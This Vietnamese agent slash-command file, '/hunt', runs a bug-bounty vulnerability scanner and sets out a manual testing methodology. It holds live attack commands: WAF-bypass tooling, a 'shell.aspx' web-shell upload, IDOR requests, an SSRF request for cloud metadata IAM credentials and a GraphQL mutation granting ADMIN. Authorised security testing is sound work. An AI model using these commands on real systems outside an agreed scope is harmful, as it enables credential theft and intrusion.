---
description: "Chạy kiểm thử lỗ hổng bằng poirot/tools/hunt.py, gọi vuln_scanner.sh trên dữ liệu recon. Nếu chưa có thư mục recon thì chạy recon trước. Cú pháp: /hunt target.com."
---

# /hunt

Điểm gọi cho chế độ thông thường là **script production có sẵn**. Các phần phương pháp phía dưới dùng để đọc hiểu hoặc điều tra thủ công một endpoint/nhóm lỗi, không phải yêu cầu agent tự viết lại pipeline.

## Chạy script

```bash
# Nếu đã có recon/<target>/ thì chỉ chạy scanner:
python3 poirot/tools/hunt.py --target target.com --scan-only

# Chưa có recon thì chạy đủ recon rồi scan:
python3 poirot/tools/hunt.py --target target.com

# Chế độ nhanh: ít phép kiểm hơn.
python3 poirot/tools/hunt.py --target target.com --quick
```

Script đọc `recon/<target>/` gồm subdomain, host sống, URL và ứng viên do gf phân loại; gọi `poirot/tools/vuln_scanner.sh recon/<target>/`; ghi `findings/<target>/` và summary.txt. Bộ quét nguồn mô tả gồm XSS/dalfox, SQLi verifier, SSTI canary phép tính, race, RCE PoC và MFA/SAML.

Đầu ra cần cho thấy các pha scanner thực sự chạy và dashboard kết thúc, thay vì chỉ đọc file/lập kế hoạch lặp. Banner mẫu của nguồn ghi poirot v4.3, target/mode/output/auth rồi tiến độ XSS/SQLi/SSTI; đó là minh họa định dạng, không phải xác nhận phiên bản hiện tại.

`--no-banner` phù hợp khi pipe/CI. Có thể pipe qua `python3 poirot/tools/dashboard.py --tail --kind scan --target target.com` để xem tiến độ theo pha.

## Cú pháp lệnh slash

- `/hunt target.com`: recon rồi scan khi cần.
- `/hunt target.com --quick`: lượt kiểm tra ngắn hơn.
- `/hunt target.com --vuln-class idor`: điều tra thủ công nhóm cụ thể.
- `/hunt target.com --source-code ./repo`: đọc source kết hợp endpoint thật.
- `/hunt target.com --chrome`: điều khiển trình duyệt, cần Chrome MCP.
- `/hunt targets.txt`: danh sách nhiều mục tiêu.

**`--vuln-class`, `--source-code`, `--chrome` và cách nhiều target ở trên là chỉ dẫn cho chế độ thủ công của command; không phải các option mà `poirot/tools/hunt.py` tự nhận.**

## Khi agent chỉ lặp kế hoạch

Triệu chứng: recon đã có dữ liệu nhưng hunt chỉ đọc lại file, giải thích phương pháp và không gọi scanner. Nguyên nhân thường là model hiểu phần tham khảo thành các bước phải tự triển khai.

Gọi thẳng trong shell:

```bash
python3 poirot/tools/hunt.py --target target.com --scan-only
```

Nếu scanner báo thiếu phụ thuộc:

```bash
bash poirot/tools/external_arsenal.sh  # Xem công cụ có sẵn; cài công cụ còn thiếu theo môi trường.
```

Có thể yêu cầu agent: “Chạy `python3 poirot/tools/hunt.py --target target.com --scan-only` rồi báo đầu ra thực tế; dùng script hiện có.”

## Tách phiên và nhiều mục tiêu

Một phiên cho một target để tránh dùng nhầm payload, finding và giả định công nghệ của mục tiêu trước:

```bash
claude  →  /hunt targetA.com   # Terminal thứ nhất.
claude  →  /hunt targetB.com   # Terminal thứ hai, dùng tiến trình riêng.
```

Tệp targets.txt có mỗi dòng một domain:

```
api.target.com
app.target.com
admin.target.com
```

Gọi script lần lượt:

```bash
while read -r t; do
  python3 poirot/tools/hunt.py --target "$t" --quick
done < targets.txt
```

## Chế độ đọc mã

hunt.py không trực tiếp nhận repo source. Quy trình thủ công là tìm secret, lập bản đồ route→controller để xem quyền, tìm sink eval/exec/unserialize/SQL nối chuỗi, rồi đối chiếu đường thật trong `recon/<target>/live/urls.txt`. Một match trong source phải được theo dữ liệu và xác minh điều kiện tới được.

## Chế độ Chrome MCP

Cần Chrome MCP được cấu hình trong môi trường agent. Dùng cho OAuth/SSO/2FA có JavaScript, DOM XSS, WebSocket, SPA React/Vue/Angular và upload/form thực tế. Đây là luồng thủ công, không do hunt.py điều khiển.

# Phương pháp tham khảo cho điều tra sâu

Chỉ dùng phần này khi đang xét endpoint, `--vuln-class`, source hoặc chuỗi riêng. Lệnh hunt thông thường đã gọi script phía trên.

## 1. Đọc trước khi thử, khoảng 15 phút

Đọc domain/path cho phép và loại trừ, loại tác động nhận báo cáo, yêu cầu kiểm thử và bảng thưởng. Tìm disclosure ở `https://hackerone.com/TARGET_NAME/hacktivity` hoặc Hacktivity query theo target và IDOR/SSRF. Ghi endpoint, tham số, thiếu sót, PoC và outcome; không suy mức thưởng từ chương trình khác.

## 1.5. Nhận diện WAF, khoảng 1 phút

```bash
# Nhận diện chủ động; ví dụ cài bằng pip install wafw00f.
wafw00f "https://$TARGET"
wafw00f "https://$TARGET" -a   # Thử các chữ ký nhận diện được hỗ trợ.

# Đọc header thủ công.
curl -sIk "https://$TARGET" | grep -iE "cf-ray|x-amzn|x-cdn|x-sucuri|akamai|server:"
curl -sIk "https://$TARGET" | grep -iE "set-cookie:.*(cf_|incap_ses|visid_incap|TS[0-9a-f]{6}|barra)"
```

Nguồn gợi ý Cloudflare→origin IP/encoding; AWS WAF→comment SQL/body-size handling; Imperva→Unicode/parameter pollution; F5→double slash/cookie TS. Đây là các giả thuyết theo parser/cấu hình cụ thể, không phải bypass chắc chắn theo tên vendor. IP origin cũng phải được phép kiểm tra.

## 2. Nhận diện công nghệ, khoảng 2 phút

```bash
TARGET="target.com"
curl -sI "https://$TARGET" | grep -iE "server|x-powered-by|x-aspnet|x-runtime|x-generator"
```

| Công nghệ | Hướng đặt câu hỏi |
|---|---|
| Rails/Laravel | Mass assignment, quyền đối tượng |
| Django | Quyền ModelViewSet, template theo cách ứng dụng dùng |
| Flask | Hàm render_template_string và chức năng lấy nội dung URL |
| Express/Node | Ô nhiễm prototype và duyệt vượt thư mục |
| Spring Boot | Actuator, xử lý biểu thức và template |
| Next.js | Hành động server/fetch/redirect có ràng buộc đúng |
| GraphQL | Schema, node, quyền mutation/field |

## Khi gặp 403

Đối chiếu header/path/method, fingerprint và body mẫu chặn trước khi kết luận ngõ cụt:

```bash
# 1. Ma trận header/path/method, tự nhận diện WAF.
poirot/tools/bypass_403.sh "https://$TARGET/blocked-endpoint"

# 2. Biến thể mã hóa payload khi từ khóa SQLi/XSS bị chặn.
poirot/tools/waf_encoder.py "<payload>" --class sqli
poirot/tools/waf_encoder.py "<payload>" --class xss

# 3. Endpoint upload bị chặn.
poirot/tools/multipart_mutator.py --file ./shell.aspx --field file \
  --url "https://$TARGET/upload" --send

# 4. Nếu phát hiện Cloudflare và các bước 1–3 không đạt, xem hướng tìm origin.
curl -s "https://crt.sh/?q=%25.$TARGET&output=json" | jq -r '.[].name_value' | sort -u

# 5. Sau khoảng năm phút vẫn chỉ 403, ghi lại rồi chuyển hướng theo phương pháp nguồn.
```

Không dùng riêng HTTP 200 làm bằng chứng vượt WAF; xem `/bypass-403` để hiểu phân loại.

## 3. Kiểm thử thủ công khi cần

### IDOR

Dùng hai tài khoản thử. Ghi ID của từng bên, giữ token A nhưng thay bằng đối tượng B, kiểm tra thao tác và response thật:

```bash
# Biến thể HTTP method:
curl -X DELETE "https://target.com/api/user/123/orders" \
  -H "Authorization: Bearer ATTACKER_TOKEN"

# Phiên bản API cũ hơn:
curl "https://target.com/api/v1/user/123/data"

# Lời gọi node() của GraphQL:
curl -X POST "https://target.com/graphql" -H "Content-Type: application/json" \
  -d '{"query":"{ node(id: \"dXNlcjoy\") { ... on User { email phone } } }"}'
```

### Quyền trên endpoint liên quan

```bash
for endpoint in export delete share archive download restore transfer admin; do
  curl -s -o /dev/null -w "$endpoint: %{http_code}\n" \
    "https://target.com/api/users/123/$endpoint" \
    -H "Authorization: Bearer ATTACKER_TOKEN"
done

curl -s "https://target.com/api/users/123/profile"  # Không gửi header xác thực.
```

### SSRF

```bash
cat recon/$TARGET/ssrf-candidates.txt | head -20

interactsh-client &
INTERACT_URL="http://$(interactsh-client --poll)"
curl "https://target.com/api/image?url=$INTERACT_URL"

# Có callback DNS thì xem tiếp khả năng truy cập đích nội bộ; DNS riêng chưa đủ chứng minh tác động đó.
curl "https://target.com/api/image?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
```

### GraphQL

```bash
curl -s -X POST "https://target.com/graphql" -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { types { name } } }"}'

# Nếu bật introspection, liệt kê mutation rồi đối chiếu đường gọi chưa xác thực:
curl -s -X POST "https://target.com/graphql" -H "Content-Type: application/json" \
  -d '{"query":"mutation { updateUserRole(userId: 456, role: ADMIN) { success } }"}'
```

## 4. Từ A tìm B/C

| A đã xác nhận | Đối chiếu tiếp |
|---|---|
| IDOR GET | PUT/DELETE và endpoint cùng nhóm |
| Vượt quyền một đường | Controller cùng nhóm, phiên bản API cũ |
| Stored XSS | Admin có xem, email/export/PDF có render |
| SSRF DNS | Dịch vụ/metadata trong scope, redirect qua bước khác |
| Liệt kê S3 | Secret trong bundle hoặc .env |
| OAuth thiếu PKCE | State, dùng lại authorization code |
| Race coupon | Credit/ví và bộ đếm |

Xác nhận A trước, B phải là hành vi có ý nghĩa khác và tự có bằng chứng thực tế. Chỉ báo chuỗi khi các mắt xích đã được chứng minh.

## 5. Ghi phiên

Tạo `targets/<target>/SESSION.md` với target/ngày/tài sản trọng tâm; **lead đang điều tra**, **ngõ cụt không cần thử lại**, **khác biệt bất thường** và **finding đã xác nhận**. Ví dụ “export trả 200 khi thiếu cookie” vẫn là bất thường cần kiểm tra dữ liệu; “A đọc/sửa hóa đơn B bằng ID” có request đối chứng mới thành finding.

## Quy tắc đổi hướng

Mỗi 20 phút hỏi có tiến triển không; nếu không, chuyển endpoint/nhóm lỗi. Dừng hướng đang lặp khi mọi request 403, hơn 20 biến thể cùng phản hồi, cần hơn 5 điều kiện chưa xác nhận, hoặc hơn 30 phút không thêm bằng chứng.

Nếu agent chỉ nói “thử XSS/IDOR”, yêu cầu **curl cụ thể cho endpoint X**, gồm URL, header với placeholder token và body. Chuyển ý tưởng thành một phép thử có thể quan sát thay vì thêm lời mô tả chung.

## Ghi nhớ và bước sau recon

Khi kết thúc, dùng `/remember` lưu tóm tắt để pickup tiếp tục lần sau; lỗi ghi nhớ theo nguồn là không nghiêm trọng, không làm mất kết quả kiểm thử đã lưu.

hunt.py tự chạy lead_board ingest và eol_check sau recon trừ khi `--skip-leads`. Thêm `--graphql` để kiểm tra GraphQL tìm được và `--cve-hunt` cho lượt CVE tập trung:

```bash
python3 poirot/tools/hunt.py --target target.com --graphql --cve-hunt
python3 poirot/tools/lead_board.py next target.com
```
